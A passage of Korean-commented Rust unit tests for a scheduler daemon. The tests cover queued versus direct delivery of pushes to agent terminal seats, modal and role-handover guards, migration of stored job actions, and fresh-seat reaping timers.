        assert!(text.contains("무이상 무기록"), "무이상 무기록 규약 문구가 있어야 한다");
    }

    /// ★`Job::via_queue` 는 **추가-전용** 필드다: 구 schedule.json(필드 부재)은 false 로 읽히고,
    /// 그 잡들은 종전대로 직접 주입 경로를 탄다(무회귀).
    #[test]
    fn via_queue_defaults_false_for_legacy_schedule_files() {
        let legacy: Job = serde_json::from_value(json!({
            "id": "legacy", "action": "push", "to": "master", "text": "x"
        }))
        .expect("구 파일 파싱");
        assert!(!legacy.via_queue, "부재 = false(기존 잡 전원 무회귀)");
        let opted: Job = serde_json::from_value(json!({
            "id": "new", "action": "push", "to": "cso", "text": "x", "via_queue": true
        }))
        .expect("신 파일 파싱");
        assert!(opted.via_queue);
    }

    /// ★배달 선택은 대상 좌석이 확정된 **뒤** 한 지점에서만 갈린다 — `fresh` 경로와 일반 경로가
    /// **같은 함수**를 부르지 않으면 `fresh: true` 하나로 게이트를 통째 우회할 수 있다.
    /// (소스 핀 — 행동 검체는 아래 `deliver_push_branches_are_observable` 가 진다.)
    #[test]
    fn source_pin_both_push_paths_share_one_delivery_choice() {
        let src = include_str!("schedule.rs");
        let at = src.find("async fn fire_push(").expect("fire_push 소실");
        // fire_push 본문만 자른다 — 바로 뒤의 `deliver_push`(그 안에 직접 주입이 **있어야** 한다)를
        // 포함하면 아래 음성 단언이 자기 자신을 잡는다.
        let end = src[at..]
            .find("fn deliver_push(")
            .map(|e| at + e)
            .expect("deliver_push 소실");
        let body = &src[at..end];
        // ★(0.14.52 · S-a C6a) both paths call `deliver_push_with` (the fire task then waits for the writer's verdict).
        assert_eq!(
            body.matches("deliver_push_with(daemon, job, sid, text,").count(),
            2,
            "fresh 경로와 일반 경로 **양쪽**이 같은 배달 선택을 타야 한다"
        );
        assert!(
            !body.contains("inject(daemon, sid, text)?;"),
            "fire_push 안에 직접 주입이 남아 있다(via_queue 가 우회된다)"
        );
        // ★fresh 의 TTL 회수 배선(리뷰 R2 · claude minor로 **재핀**).
        //
        // R1 은 "회수 등록이 배달 **앞**" 을 핀으로 박았다. 그 순서 자체가 결함이었다:
        // `effective_close_ttl` 은 `close_after_secs: 0` 을 그대로 Some(0) 으로 돌리므로
        // 멀티스레드 런타임에서 회수 태스크가 **배달보다 먼저** 좌석을 닫을 수 있었다
        // (`deliver_push` 가 SeatGone·"surface gone" 으로 실패 — 종전 순서에는 없던 경로).
        //
        // 지켜야 할 불변은 순서가 아니라 **무조건성**이다: 성공·실패 어느 반환 경로에서도
        // 회수가 걸려야 갓 띄운 좌석이 누수되지 않는다. 그래서 배달 결과를 손에 쥔 채
        // (`let delivered = deliver_push(...);`) 등록하고 그 뒤에 `?` 로 전파한다.
        let ttl_at = body.find("effective_close_ttl(job)").expect("fresh TTL 회수 배선이 사라졌다");
        let deliver_at = body.find("deliver_push_with(daemon, job, sid, text,").expect("배달 호출 소실");
        assert!(
            deliver_at < ttl_at,
            "TTL 회수 등록이 배달 시도보다 앞이다 — close_after_secs:0 에서 회수가 배달을 앞지른다"
        );
        assert!(
            body.contains("let delivered = match deliver_push_with(daemon, job, sid, text, None, &mut handed) {")
                && body.contains("let how = delivered?;"),
            "배달 결과를 보류한 채 회수를 등록하는 구조가 아니다 — 실패 경로에서 좌석이 누수된다"
        );
    }

    /// ★행동 검체(리뷰 R1 · codex major): `deliver_push` 의 **두 분기를 실제로 실행**해
    /// 큐 적재와 직접 주입을 관측한다. 소스 문자열 검체만으로는 `deliver_push` 를 항상 주입으로
    /// 바꿔도 호출 문자열이 그대로라 초록이었다.
    #[test]
    fn deliver_push_branches_are_observable() {
        let daemon = test_daemon();
        let s = daemon
            .create_surface(None, Some("sleep 30".into()), None, Some("cso".into()), 24, 80)
            .expect("좌석 생성");
        daemon.roles.lock().unwrap().insert("cso".into(), s.id);
        daemon.surfaces.lock().unwrap().insert(s.id, s.clone());
        // ★(리뷰 R2) 목적지 적격성은 **에이전트 등록**을 요구한다(빈 셸은 대상이 아니다).
        *s.agent_meta.lock().unwrap() = Some(("claude".into(), "/usr/local/bin/claude".into()));
        let depth = || s.pending_queue.lock().unwrap().len();

        // ① 직접 주입 분기 — 큐에는 아무것도 남지 않는다(§8 "스케줄 push 는 큐를 우회한다").
        let direct: Job = serde_json::from_value(json!({
            "id": "direct", "action": "push", "to": "cso", "text": "x"
        }))
        .unwrap();
        assert!(!direct.uses_queue());
        assert_eq!(deliver_push(&daemon, &direct, s.id, "[schedule direct] 본문", None), Ok("pushed"));
        assert_eq!(depth(), 0, "직접 주입이 큐에 적재됐다(경로가 뒤바뀌었다)");

        // ② 큐 경유 분기 — 좌석 활성 큐에 남고 **주입은 배달자(게이트 통과 후)가 한다**.
        let queued: Job = serde_json::from_value(json!({
            "id": "cso-alert-inbox-check-60m", "action": ACTION_PUSH_QUEUED, "to": "cso", "text": "x"
        }))
        .unwrap();
        assert!(queued.uses_queue(), "action 만으로도 큐 경유여야 한다(via_queue 필드 없이)");
        assert_eq!(
            deliver_push(&daemon, &queued, s.id, "[schedule cso-alert-inbox-check-60m] 점검", None),
            Ok("queued")
        );
        assert_eq!(depth(), 1, "큐 경유가 적재하지 않았다");
        let e = s.pending_queue.lock().unwrap()[0].clone();
        assert_eq!(e.origin, "schedule", "큐 항목의 경로 태그가 schedule 이 아니다");
        // ★발신 라벨은 **그 잡**이다(종전 "daemon" → 원장에서 스케줄 발화가 데몬 경보로 찍혔다).
        assert_eq!(e.from.as_deref(), Some("schedule:cso-alert-inbox-check-60m"));
        // surface ref 형식이 아니므로 원장에서는 from_label 로 간다(§8 from 계약 준수).
        let (from, label) = crate::delivery::split_queue_from(e.from.as_deref());
        assert_eq!(from, None, "임의 문자열이 원장 from(surface ref)에 들어갔다");
        assert_eq!(label.as_deref(), Some("schedule:cso-alert-inbox-check-60m"));

        // ③' 직접 주입 분기도 **같은 역할 가드**를 받는다(리뷰 R2 · claude minor).
        //     종전에는 큐 경유에만 가드가 있어 기존 builtin push 전원(하트비트 등)이 인계 경쟁을
        //     그대로 졌다 — 인계가 끝난 뒤의 주입은 버려진 셸에 타이핑된다.
        {
            let mut roles = daemon.roles.lock().unwrap();
            roles.insert("cso".into(), s.id + 4_242); // 인계 완료(다른 좌석이 역할을 가져갔다)
        }
        let direct_err = deliver_push(
            &daemon,
            &direct,
            s.id,
            "[schedule direct] 인계 뒤 본문",
            Some(crate::alert_route::RoleGuard::Exact("cso")),
        )
        .expect_err("인계된 뒤에도 구 좌석에 직접 주입했다");
        assert!(direct_err.contains("handed over"), "실패 사유가 인계 경쟁이 아니다: {direct_err}");
        assert_eq!(depth(), 1, "직접 주입 거절이 큐를 건드렸다");
        // 가드가 없으면(좌석을 지목받은 fresh·if_absent:launch 경로) 종전대로 주입된다.
        assert_eq!(
            deliver_push(&daemon, &direct, s.id, "[schedule direct] 지목 본문", None),
            Ok("pushed"),
            "좌석을 지목받은 경로까지 가드가 막았다(무회귀 위반)"
        );
        daemon.roles.lock().unwrap().insert("cso".into(), s.id); // 원복

        // ③ 역할 가드 — 대상을 역할로 골랐다면 인계 뒤 적재는 거절된다.
        daemon.roles.lock().unwrap().insert("cso".into(), s.id + 9_999);
        let err = deliver_push(
            &daemon,
            &queued,
            s.id,
            "[schedule x] y",
            Some(crate::alert_route::RoleGuard::Exact("cso")),
        )
        .expect_err("인계된 뒤에도 버려진 셸에 적재됐다");
        assert!(err.contains("role_changed"), "실패 사유가 인계 경쟁이 아니다: {err}");
        assert_eq!(depth(), 1, "거절인데 항목이 늘었다");
        let _ = crate::governance::close_surface(&daemon, s.id, crate::governance::CloseCause::Reap);
    }

    /// ★(0.14.41 · U8 P1) 스케줄 **직접 push** 도 대상 좌석 화면에 질문·선택 창(모달)이 전경이면 본문을
    /// 쓰지 않고 좌석 큐로 우회한다 — 종전에는 게이트가 전혀 없어 하트비트·wakeup 문안이 오너의 질문 창에
    /// 타이핑됐다(그 CR 이 기본 선택지를 누를 수 있다 · 조사 RC4). 판정 술어는 큐 배달 게이트와 같은
    /// 것이라(`modal_foreground` ∨ 선택기 행) 적재된 항목은 모달이 닫힌 뒤에 배달된다. 모달이 아니면
    /// 종전과 같은 직접 주입이다(`deliver_push_branches_are_observable` 가 그 대조군).
    #[test]
    fn u8_p1_direct_push_diverts_to_the_seat_queue_on_a_foreground_modal() {
        let daemon = test_daemon();
        let s = daemon
            .create_surface(None, Some("sleep 30".into()), None, Some("cso".into()), 24, 80)
            .expect("좌석 생성");
        daemon.roles.lock().unwrap().insert("cso".into(), s.id);
        daemon.surfaces.lock().unwrap().insert(s.id, s.clone());
        *s.agent_meta.lock().unwrap() = Some(("claude".into(), "/usr/local/bin/claude".into()));
        let screen = cys::first_run_gates::fixtures::LIVE_PERMISSION_PROMPT.replace('\n', "\r\n");
        {
            let mut p = s.parser.lock().unwrap();
            p.process(b"\x1b[2J\x1b[H");
            p.process(screen.as_bytes());
        }
        let direct: Job = serde_json::from_value(json!({
            "id": "direct", "action": "push", "to": "cso", "text": "x"
        }))
        .unwrap();
        assert!(!direct.uses_queue());
        assert_eq!(
            deliver_push(&daemon, &direct, s.id, "[heartbeat] 5분 보고", None),
            Ok("queued(modal)"),
            "권한 창이 전경인데 직접 주입했다(본문·CR 이 선택지를 누른다)"
        );
        let q = s.pending_queue.lock().unwrap().clone();
        assert_eq!(q.len(), 1, "모달 우회가 좌석 큐에 적재하지 않았다");
        assert_eq!(q[0].origin, "schedule");
        assert_eq!(q[0].from.as_deref(), Some("schedule:direct"));
        let _ = crate::governance::close_surface(&daemon, s.id, crate::governance::CloseCause::Reap);
    }

    /// ★강등 실행 검체(리뷰 R1 · codex blocking): 구 데몬의 `fire()` 는 action 을
    /// `push`·`command` 로만 분기하고 나머지는 `unknown action` 에러다. 이 잡의 action 이
    /// 그 집합에 들어가는 순간 **롤백한 데몬이 게이트 없이 주입한다**.
    #[test]
    fn a_downgraded_daemon_rejects_the_queue_job_instead_of_injecting() {
        // 구 데몬의 분기를 그대로 재현한 순수 함수(그쪽 코드는 여기서 실행할 수 없다).
        fn legacy_dispatch(action: &str) -> Result<&'static str, String> {
            match action {
                "push" => Ok("fire_push"),
                "command" => Ok("fire_command"),
                other => Err(format!("unknown action '{other}'")),
            }
        }
        let mut jobs: Vec<serde_json::Value> = Vec::new();
        apply_builtin_jobs(&mut jobs);
        let j = jobs
            .iter()
            .find(|j| j["id"].as_str() == Some("cso-alert-inbox-check-60m"))
            .expect("점검 잡 부재");
        let action = j["action"].as_str().unwrap();
        assert!(
            legacy_dispatch(action).is_err(),
            "구 데몬이 이 잡을 실행한다 — 강등이 곧 게이트 우회다"
        );
        // 신 데몬은 두 표현 모두 큐 경유로 읽는다.
        for a in [ACTION_PUSH_QUEUED, "push"] {
            let job: Job = serde_json::from_value(json!({
                "id": "x", "action": a, "to": "cso", "text": "t",
                "via_queue": a == "push"
            }))
            .unwrap();
            assert!(job.uses_queue(), "{a} 가 큐 경유로 읽히지 않았다");
        }
        // 다른 builtin(직접 주입이 계약인 잡)은 여전히 구 데몬이 아는 action 이다 — 무회귀.
        for other in jobs.iter().filter(|x| x["id"].as_str() != Some("cso-alert-inbox-check-60m")) {
            let a = other["action"].as_str().unwrap();
            assert!(LEGACY_ACTIONS.contains(&a), "{} 의 action 이 바뀌었다: {a}", other["id"]);
        }
    }

    /// ★표적 마이그레이션(리뷰 R1 · codex blocking): 구 빌드가 심어 둔 **동버전** 잡은
    /// `apply_builtin_jobs` 가 무접촉으로 지나간다 — 그러면 저장된 `action:"push"` 가 남아
    /// 큐 우회 주입이 계속된다. 전역 버전 범프는 §B-5 금지(다른 builtin 의 운영자 편집 소실)이므로
    /// **같은 id·같은 마커 항목의 그 필드만** 고친다.
    #[test]
    fn stored_legacy_push_action_is_migrated_in_place_without_a_version_bump() {
        let mut jobs: Vec<serde_json::Value> = vec![json!({
            "id": "cso-alert-inbox-check-60m",
            "every_minutes": 120,                       // 운영자가 손으로 고친 주기
            "action": "push",                            // 구 빌드가 심은 값
            "to": "cso",
            "if_absent": "skip",
            "via_queue": true,
            "text": "운영자가 고친 문안",
            "_builtin": "alert",
            "_builtin_version": BUILTIN_JOBS_VERSION
        })];
        let (changed, conflicts, _) = apply_builtin_jobs(&mut jobs);
        assert!(changed, "저장된 구 action 이 그대로 남았다(강등 시 게이트 우회)");
        assert!(conflicts.is_empty());
        let j = &jobs[0];
        assert_eq!(j["action"].as_str(), Some(ACTION_PUSH_QUEUED));
        assert_eq!(j["via_queue"].as_bool(), Some(true));
        // ★운영자 편집은 **그대로** 남는다(통째 교체가 아니라 그 필드만 고쳤다는 증거).
        assert_eq!(j["every_minutes"].as_u64(), Some(120), "운영자 주기 편집이 소실됐다");
        assert_eq!(j["text"].as_str(), Some("운영자가 고친 문안"), "운영자 문안이 소실됐다");
        assert_eq!(BUILTIN_JOBS_VERSION, 2, "표적 이관에 전역 버전을 올렸다(§B-5 위반)");
        // 재실행 무접촉(멱등).
        let (c2, _, _) = apply_builtin_jobs(&mut jobs);
        assert!(!c2, "이관 뒤 재실행이 또 바꾼다(비멱등)");
        // 사용자가 그 id 를 선점한 경우(마커 불일치)는 손대지 않는다 — 종전 계약 불변.
        let mut theirs: Vec<serde_json::Value> = vec![json!({
            "id": "cso-alert-inbox-check-60m", "action": "push", "to": "master"
        })];
        let (c3, conf3, _) = apply_builtin_jobs(&mut theirs);
        assert!(!c3 || theirs[0]["action"].as_str() == Some("push"));
        assert_eq!(theirs[0]["action"].as_str(), Some("push"), "사용자 잡의 action 을 바꿨다");
        assert!(conf3.contains(&"cso-alert-inbox-check-60m".to_string()), "선점 conflict 미보고");
    }
}

// ═════════════════ 독립 판정(triage R3-WP3B) — 잔여 지적 재현 검체 ═════════════════
// 현재 HEAD 에서 **실패하도록** 쓰였다. 통과하면 그 지적은 반증이다.
#[cfg(test)]
mod triage_schedule {
    use super::*;
    use serde_json::json;
    use std::sync::atomic::Ordering;
    use super::tests::test_daemon;

    /// [codex #8 blocking] 강등 안전이 builtin 만 덮고, **지원한다고 문서화한 opt-in 표현**은 덮지 않는다.
    ///
    /// `Job::uses_queue`(schedule.rs:113)는 `action:"push" + via_queue:true` 도 큐 경유로 인정한다.
    /// 그 표현으로 저장된 잡을 구 데몬(=`via_queue` 미지 필드 무시)이 읽으면 `"push"` 로 보고
    /// `fire_push` → 직접 `inject` 를 한다 — 큐가 지키던 초안·승인대기·alt-screen 게이트가
    /// 통째로 사라진다.
    #[test]
    fn triage_x8_queue_required_job_is_stored_in_a_downgrade_rejected_action() {
        let job: Job = serde_json::from_value(json!({
            "id": "operator-opt-in", "action": "push", "to": "cso",
            "text": "x", "every_minutes": 60, "via_queue": true
        }))
        .expect("추가-전용 스키마");
        assert!(job.uses_queue(), "전제: 신 데몬은 이 표현을 큐 경유로 읽는다");
        assert_eq!(
            job.action, ACTION_PUSH_QUEUED,
            "큐 경유가 계약인 잡이 구 데몬이 **수용**하는 action 으로 저장돼 있다(강등 시 직접 주입)"
        );
    }

    /// [codex #9 blocking] fresh 좌석 회수가 큐에 적재된 일감을 파괴한다.
    ///
    /// `fire_push`(schedule.rs:1043-1050)는 `deliver_push` 가 `"queued"`(=적재 성공, 배달 아님)
    /// 를 돌려줘도 `effective_close_ttl` 로 회수 타이머를 **무조건** 건다. `close_after_secs:0`
    /// 은 `Some(0)` 이라(:897-900) 배달 게이트가 열리기 전에 `close_surface` 가 돌고,
    /// 그 경로는 활성 큐를 폐기한다(governance.rs:4277 `drain_active_except_inflight`).
    #[test]
    fn triage_x9_queued_fresh_job_does_not_arm_an_immediate_reclamation() {
        let job: Job = serde_json::from_value(json!({
            "id": "fresh-queued", "action": ACTION_PUSH_QUEUED, "to": "w", "text": "x",
            "at": 1_700_000_000i64, "fresh": true, "close_after_secs": 0,
            "launch": {"role": "w", "agent": "claude"}
        }))
        .expect("스키마");
        assert!(job.uses_queue() && job.fresh, "전제: 큐 경유 + fresh");
        assert_ne!(
            effective_close_ttl(&job),
            Some(0),
            "큐 경유 배달은 준비 게이트를 기다리는데 회수는 즉시다 — 적재된 일감이 배달 전에 폐기된다"
        );
    }

    /// ★(성찰 A4 · blocking) **보류 중인 fresh 작업을 좌석과 함께 회수하지 않는다.**
    ///
    /// 실행 반례(종전): `push_queued + fresh:true + close_after_secs:0`(→ 하한 60초) 적재 후
    /// 승인 대기 1,800초가 지나면 활성 큐에 항목이 남아도 `close_surface(…, Reap)` 이 조건 없이
    /// 돌아 그 항목이 `queue.dropped` 로 폐기됐다 — 잡의 일감은 끝내 실행되지 않는데 그 사실은
    /// 이미 `schedule.fired{detail:"queued"}`(성공)로 보고된 뒤다.
    ///
    /// 전체 경로(60초 TTL + 1,800초 유예 = **1,860초**)를 1000배 압축 시계로 그대로 돈다
    /// ([`ReapTiming::compressed`] — 경계 건수·순서는 프로덕션과 동일하다). 상수 자체의 값과
    /// **분리**는 `fresh_reap_constants_separate_leak_period_from_delivery_grace` 가 핀한다.
    #[tokio::test]
    async fn triage_a4_a_pending_queue_item_defers_the_fresh_seat_reap() {
        let daemon = test_daemon();
        let s = daemon
            .create_surface(None, Some("sleep 30".into()), None, Some("w-fresh-1".into()), 24, 80)
            .expect("좌석 생성");
        daemon.roles.lock().unwrap().insert("w-fresh-1".into(), s.id);
        daemon.surfaces.lock().unwrap().insert(s.id, s.clone());
        *s.agent_meta.lock().unwrap() = Some(("claude".into(), "/usr/local/bin/claude".into()));
        // 적재(승인 대기) — 배달자가 게이트를 통과시키기 전까지 이 항목은 활성 큐에 남는다.
        let job: Job = serde_json::from_value(json!({
            "id": "fresh-queued", "action": ACTION_PUSH_QUEUED, "to": "w", "text": "x",
            "fresh": true, "close_after_secs": 0, "launch": {"role": "w", "agent": "claude"}
        }))
        .expect("스키마");
        assert_eq!(effective_close_ttl(&job), Some(QUEUED_CLOSE_MIN_TTL_SECS), "전제: 하한 60초");
        assert_eq!(
            deliver_push(&daemon, &job, s.id, "[schedule fresh-queued] 본문", None),
            Ok("queued")
        );
        let depth = || s.pending_queue.lock().unwrap().len();
        assert_eq!(depth(), 1, "전제 불성립 — 적재되지 않았다");

        let mut rx = daemon.bus.subscribe();
        let d = Arc::clone(&daemon);
        let sid = s.id;
        let handle = tokio::spawn(async move {
            reap_fresh_seat(d, sid, "fresh-queued".into(), ReapTiming::compressed(QUEUED_CLOSE_MIN_TTL_SECS), true).await;
        });

        // 유예 경계(60 + 1,800)에서 **전용 안내 이벤트 1건**이 나온다.
        let notice = tokio::time::timeout(Duration::from_secs(30), async {
            loop {
                let e = rx.recv().await.expect("버스");
                if e["name"] == "schedule.fresh_reap_deferred" {
                    return e;
                }
                assert_ne!(e["name"], "queue.dropped", "보류 중인 일감이 폐기됐다");
            }
        })
        .await
        .expect("유예 경계에서 안내 이벤트가 오지 않았다(조용히 회수했거나 영영 기다린다)");
        assert_eq!(notice["payload"]["job"], json!("fresh-queued"));
        assert_eq!(notice["payload"]["waited_ms"], json!(QUEUED_DELIVERY_GRACE_SECS),
            "안내가 유예 경계가 아닌 곳에서 났다");
        assert_eq!(notice["payload"]["grace_secs"], json!(QUEUED_DELIVERY_GRACE_SECS));
        // ★그 순간의 사실(이 스레드는 await 하지 않았으므로 회수 태스크는 진행하지 않는다):
        //   좌석 보존 · 항목 보존 · 주입 0.
        assert!(daemon.get_surface(sid).is_some(), "미완료 항목이 있는데 좌석을 닫았다");
        assert_eq!(depth(), 1, "미완료 항목이 큐에서 사라졌다(주입 또는 폐기)");

        // 처분이 정해지면(배달·만료) 그때 회수된다 — 무한 보류가 아니다.
        s.pending_queue.lock().unwrap().clear();
        tokio::time::timeout(Duration::from_secs(30), handle)
            .await
            .expect("처분이 정해졌는데 회수가 끝나지 않았다")
            .expect("회수 태스크 패닉");
        assert!(
            daemon.get_surface(sid).is_none_or(|x| x.exited.load(Ordering::Relaxed)),
            "처분이 정해졌는데 좌석이 회수되지 않았다(누수)"
        );
    }

    /// ★(성찰 A4) '누수 방지 주기' 와 '배달 유예' 는 **다른 상수**다 — 한 숫자로 묶여 있어서
    /// 반복 fresh 잡의 기본 TTL 을 바꾸면 배달 유예가 함께 움직였다.
    #[test]
    fn fresh_reap_constants_separate_leak_period_from_delivery_grace() {
        assert_eq!(FRESH_RECURRING_DEFAULT_TTL_SECS, 1800, "누수 방지 주기");
        assert_eq!(QUEUED_DELIVERY_GRACE_SECS, 1800, "배달 유예 안내 경계");
        assert_eq!(QUEUED_CLOSE_MIN_TTL_SECS, 60, "큐 경유 회수 하한");
        // 실행 반례의 전체 경로: 60초 TTL + 1,800초 유예 = 1,860초.
        assert_eq!(QUEUED_CLOSE_MIN_TTL_SECS + QUEUED_DELIVERY_GRACE_SECS, 1_860);
        let src = include_str!("schedule.rs");
        // ★needle 을 쪼개 조립한다 — `include_str!` 은 **이 검체 자신**도 읽으므로 통짜
        //   리터럴을 쓰면 검체가 자기 문자열에 걸려 언제나 실패한다(자기참조 함정).
        let fused = format!("{}{}", "QUEUED_CLOSE_MAX_WAIT_SECS: u64 = ", "FRESH_RECURRING_DEFAULT_TTL_SECS");
        assert!(!src.contains(&fused), "두 성질이 다시 한 상수로 묶였다");
        // 회수는 **조건부**다: 미완료 항목이 있으면 닫지 않는다.
        let body = src
            .split("async fn reap_fresh_seat(")
            .nth(1)
            .expect("회수 함수 소실");
        let body = &body[..body.find("\n}\n").expect("함수 끝")];
        assert!(
            body.contains("while d.get_surface(sid).is_some() && surface_queue_pending(&d, sid)"),
            "회수 대기가 '좌석 소멸'과 '처분 확정'을 다시 한 술어로 접었다"
        );
        assert!(
            !body.contains("waited < QUEUED"),
            "시간 상한이 다시 회수 조건이 됐다(미완료 항목이 좌석과 함께 폐기된다)"
        );
    }

    /// [codex #13 major] 표적 마이그레이션이 운영자의 **임의** action 편집을 덮어쓴다.
    ///
    /// 조건이 "구 표현(`push`)인가" 가 아니라 "코드 정의와 다른가" 다(schedule.rs:341-342).
    /// 같은 id·같은 마커를 유지한 채 action 을 `command` 로 바꾼 운영자 잡은 다음 부트에서
    /// `push_queued` 로 바뀌어 설정한 명령이 돌지 않고 그 문자열이 inbox 잡이 된다.
    #[test]
    fn triage_x13_migration_preserves_an_operator_non_push_action() {
        let mut jobs = vec![json!({
            "id": "cso-alert-inbox-check-60m",
            "every_minutes": 60,
            "action": "command",
            "command": "cys status --json > /tmp/cso-inbox.json",
            "_builtin": "alert",
            "_builtin_version": BUILTIN_JOBS_VERSION
        })];
        let (_changed, _conflicts, _) = apply_builtin_jobs(&mut jobs);
        assert_eq!(
            jobs[0]["action"].as_str(),
            Some("command"),
            "운영자가 바꾼 action 이 무언 소실됐다(§B-5 수기 편집 보존 위반)"
        );
    }
}

// ═════════════════ 수렴(R3-WP3B) — 고침이 세운 불변식의 회귀 핀 ═════════════════
#[cfg(test)]
mod converge_schedule {
    use super::*;
    use serde_json::json;

    /// ★X8: 저장된 표현도 정규형으로 접힌다 — **그리고 `push` 이외의 action 은 건드리지 않는다**
    /// (그것을 건드리는 것이 X13 과 같은 부류의 운영자 편집 소실이다).
    #[test]
    fn converge_stored_queue_action_is_canonicalized_but_only_from_push() {
        let mut jobs = vec![
            json!({"id": "a", "action": "push", "to": "cso", "text": "x", "via_queue": true}),
            json!({"id": "b", "action": "command", "command": "true", "via_queue": true}),
            json!({"id": "c", "action": "push", "to": "master", "text": "x"}),
        ];
        assert!(canonicalize_stored_queue_actions(&mut jobs), "구 표현이 그대로 남았다");
        assert_eq!(jobs[0]["action"].as_str(), Some(ACTION_PUSH_QUEUED));
        assert_eq!(jobs[1]["action"].as_str(), Some("command"), "다른 action 을 큐 표현으로 덮었다");
        assert_eq!(jobs[2]["action"].as_str(), Some("push"), "큐 경유가 아닌 잡을 바꿨다");
        // 멱등.
        assert!(!canonicalize_stored_queue_actions(&mut jobs), "재실행이 또 바꾼다(비멱등)");
    }

    /// ★X9: 큐 경유 잡의 회수 하한 — 직접 주입 잡의 `0` 은 **그대로**다(무회귀).
    #[test]
    fn converge_close_ttl_floor_applies_only_to_queue_backed_jobs() {
        let mk = |v: serde_json::Value| -> Job { serde_json::from_value(v).expect("스키마") };
        let direct = mk(json!({"id": "d", "action": "push", "to": "w", "text": "x",
                               "at": 1_700_000_000i64, "fresh": true, "close_after_secs": 0}));
        assert_eq!(effective_close_ttl(&direct), Some(0), "직접 주입 잡의 운영자 0 이 바뀌었다");
        let queued = mk(json!({"id": "q", "action": ACTION_PUSH_QUEUED, "to": "w", "text": "x",
                               "at": 1_700_000_000i64, "fresh": true, "close_after_secs": 0}));
        assert_eq!(effective_close_ttl(&queued), Some(QUEUED_CLOSE_MIN_TTL_SECS));
        // 하한보다 큰 명시값은 존중한다(하한은 바닥이지 덮개가 아니다).
        let long = mk(json!({"id": "l", "action": ACTION_PUSH_QUEUED, "to": "w", "text": "x",
                             "at": 1_700_000_000i64, "fresh": true, "close_after_secs": 9_000}));
        assert_eq!(effective_close_ttl(&long), Some(9_000));
    }

    /// ★X13: 운영자가 바꾼 action 은 덮지 않고 **conflict 로 보고**한다(무음 소실 금지).
    #[test]
    fn converge_edited_builtin_action_is_reported_not_overwritten() {
        let mut jobs = vec![json!({
            "id": "cso-alert-inbox-check-60m", "every_minutes": 60, "action": "command",
            "command": "true", "_builtin": "alert", "_builtin_version": BUILTIN_JOBS_VERSION
        })];
        let (_changed, preempted, edited) = apply_builtin_jobs(&mut jobs);
        assert_eq!(jobs[0]["action"].as_str(), Some("command"), "운영자 편집이 덮였다");
        assert_eq!(
            edited,
            vec![("cso-alert-inbox-check-60m".to_string(), "command".to_string())],
            "덮지 않은 사실을 알리지 않았다(조용한 무접촉은 관측 소실이다)"
        );
        // ★(수렴 R2 · X13) 그 사실이 **예약 id 선점**으로 보고되면 운영자는 틀린 처방을 읽는다.
        assert!(
            preempted.is_empty(),
            "id 선점은 일어나지 않았는데 선점 목록에 넣었다(다른 id 로 옮기라는 틀린 안내가 나간다)"
        );
    }

    /// ★X8 잔여(major): **핫리로드도 파일을 접는다** — 메모리만 접으면 디스크는 강등 취약형이다.
    ///
    /// 신 데몬이 도는 동안 운영자가 손으로 `action:"push" + via_queue:true` 를 넣으면, 종전에는
    /// `load_jobs` 의 serde 계층이 **메모리의 Job 만** 정규화했다. 파일은 그대로 남아 강등된 구
    /// 데몬이 그것을 `push` 로 읽고 큐 준비 게이트를 우회해 직접 주입한다.
    #[test]
    fn converge_x8_hot_reload_folds_the_stored_representation_too() {
        let dir = std::env::temp_dir().join(format!(
            "cys-converge-x8-{}-{}",
            std::process::id(),
            now_epoch() as u64
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("schedule.json");
        let raw = json!({"jobs": [
            {"id": "q", "action": "push", "via_queue": true, "to": "cso", "text": "x",
             "every_minutes": 60},
            {"id": "c", "action": "command", "command": "true", "every_minutes": 5}
        ]});
        std::fs::write(&path, raw.to_string()).unwrap();
        let mut root: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert!(canonicalize_schedule_file(&path, &mut root).expect("normalization write"), "구 표현을 접지 않았다");
        let on_disk: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(
            on_disk["jobs"][0]["action"].as_str(),
            Some(ACTION_PUSH_QUEUED),
            "파일이 여전히 구 표현이다 — 강등된 구 데몬이 직접 주입한다"
        );
        assert_eq!(on_disk["jobs"][0]["via_queue"].as_bool(), Some(true), "뜻이 바뀌었다");
        assert_eq!(on_disk["jobs"][1]["action"].as_str(), Some("command"), "다른 action 을 만졌다");
        // 멱등 — 바꿀 것이 없으면 파일을 건드리지 않는다(매 틱 쓰기 금지).
        let mut again: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert!(!canonicalize_schedule_file(&path, &mut again).expect("idempotent normalization"), "재실행이 또 쓴다(비멱등)");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// ★X8 잔여: 원샷 잡 제거가 **강등 취약형을 다시 영속하지 않는다**.
    #[test]
    fn converge_x8_one_shot_removal_does_not_repersist_the_unsafe_action() {
        let mut root = json!({"jobs": [
            {"id": "once", "action": "command", "command": "true", "at": 1},
            {"id": "q", "action": "push", "via_queue": true, "to": "cso", "text": "x"}
        ]});
        drop_job_and_canonicalize(&mut root, "once");
        assert_eq!(root["jobs"].as_array().map(|a| a.len()), Some(1), "원샷 잡이 남았다");
        assert_eq!(
            root["jobs"][0]["action"].as_str(),
            Some(ACTION_PUSH_QUEUED),
            "원시 JSON 을 되쓰는 경로가 구 표현을 디스크에 다시 심었다"
        );
    }
}

/// ★(통합 2026-09-10) 병합 뒤 남은 **교차 영역 잔여**(P3·P8)의 검체. 파일 끝에 모아 병합 충돌을
/// 이 블록 하나로 국소화한다.
#[cfg(test)]
mod merge_residue_tests {
    use super::*;

    fn builtin(id: &str) -> serde_json::Value {
        builtin_jobs()
            .into_iter()
            .find(|j| j["id"].as_str() == Some(id))
            .unwrap_or_else(|| panic!("builtin '{id}' 이 없다"))
    }

    /// ★P3 — 편성 심박이 부서의 **확정 cwd** 를 넘긴다.
    ///
    /// 실패 방향: `--cwd` 없이 `javis_formation.py ensure` 를 부르면 좌석이 데몬 cwd 로 재생성되고
    /// (launchd cwd=`/`), 시드한 (acctdir, cwd) 쌍과 어긋나 신뢰 관문이 다시 선다(에러 4 재발).
    /// 반대 방향의 안전: `cys-dept cwd` 는 미등재·등재 cwd 부재에서 stdout 0 + 비0 exit 이라
    /// `${c:+…}` 가 `--cwd` 를 **생략**한다 = 종전 동작(회귀 0 · 거짓 cwd 전파 0).
    #[test]
    fn p3_formation_heartbeat_passes_the_department_cwd() {
        let cmd = builtin("formation-heartbeat")["command"].as_str().unwrap().to_string();
        assert!(
